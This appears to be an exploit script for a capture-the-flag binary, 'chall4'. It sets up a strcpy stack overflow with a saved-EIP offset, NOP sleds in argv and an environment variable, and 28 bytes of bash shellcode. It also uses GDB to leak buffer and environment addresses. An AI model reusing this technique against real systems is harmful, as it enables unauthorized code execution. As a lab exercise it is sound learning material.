#!/usr/bin/env python3
import os, re, subprocess
BIN = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), "chall4"))
OFFSET = 1036          # buffer -> saved EIP (0x408 + 4)
CALL_STRCPY = 0x804919c  # address of the "call strcpy@plt" instruction
with open(os.path.join(os.path.dirname(__file__), "..", "shellcodes", "bash_shellcode32.c")) as f:
    _hex = re.findall(r"\\x[0-9a-fA-F]{2}", f.read())[:28]
    SHELLCODE = bytes(int(h[2:], 16) for h in _hex)
assert len(SHELLCODE) == 28

GDB = "/usr/bin/gdb"
SLED_LEN = 976           # NOP sled in the argv payload
ENV_SLED_LEN = 130000    # NOP sled in the EGG environment variable
PAYLOAD_LEN = 1040       # 976 + 28 shellcode + 32 safety + 4 saved EIP


def probe(arg, env=None, aslr=True):
    """Renvoie (adresse du buffer, adresse de environ[0]) sous GDB."""
    env = {} if env is None else env
    cmd = [GDB, "-q", "-batch"]
    for c in ["set pagination off", "set confirm off", "set startup-with-shell off",
              f"set disable-randomization {'off' if aslr else 'on'}",
              "unset environment LINES", "unset environment COLUMNS",
              f"break *{CALL_STRCPY:#x}", "run",
              'printf "BUF=%#x\\n", $ebp-0x408',
              'printf "ENV=%#x\\n", *(char **)environ', "kill", "quit"]:
        cmd += ["-ex", c]
    out = subprocess.run(cmd + ["--args", BIN, arg], env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=30).stdout
    buf = int(re.search(rb"BUF=(0x[0-9a-fA-F]+)", out).group(1), 16)
    env0 = int(re.search(rb"ENV=(0x[0-9a-fA-F]+|0)", out).group(1), 16)
    return buf, env0
